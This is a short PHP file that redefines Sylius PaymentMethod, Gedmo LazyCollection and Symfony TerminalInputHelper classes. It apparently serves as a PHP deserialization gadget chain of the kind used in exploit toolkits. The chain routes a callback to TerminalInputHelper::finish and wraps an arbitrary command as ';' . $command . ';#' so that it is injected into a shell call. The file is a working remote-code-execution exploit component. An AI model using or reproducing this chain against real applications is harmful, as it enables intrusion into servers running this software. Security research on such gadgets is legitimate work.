<?php

namespace Sylius\Component\Payment\Model
{
    class PaymentMethod
    {
        protected $translationsCache;
        protected $currentLocale = 'x';

        public function __construct($command)
        {
            $this->translationsCache = new \Gedmo\References\LazyCollection($command);
        }
    }
}

namespace Gedmo\References
{
    class LazyCollection
    {
        private $callback;

        public function __construct($command)
        {
            $this->callback = [
                new \Symfony\Component\Console\Helper\TerminalInputHelper($command),
                'finish'
            ];
        }
    }
}

namespace Symfony\Component\Console\Helper
{
    class TerminalInputHelper
    {
        private $withStty = true;
        private $initialState;

        public function __construct($command)
        {
            $this->initialState = ';' . $command . ';#';
        }
    }
}
